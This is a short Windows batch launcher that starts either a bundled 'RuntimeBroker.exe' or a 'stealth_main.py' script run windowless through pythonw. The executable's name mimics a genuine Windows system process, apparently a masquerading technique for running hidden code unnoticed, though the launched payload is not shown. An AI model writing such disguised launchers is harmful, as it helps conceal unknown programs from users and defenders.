@echo off
setlocal EnableExtensions
cd /d "%~dp0"
if exist "%~dp0dist\RuntimeBroker.exe" (
    start "" "%~dp0dist\RuntimeBroker.exe"
) else (
    start "" pythonw "%~dp0stealth_main.py"
)
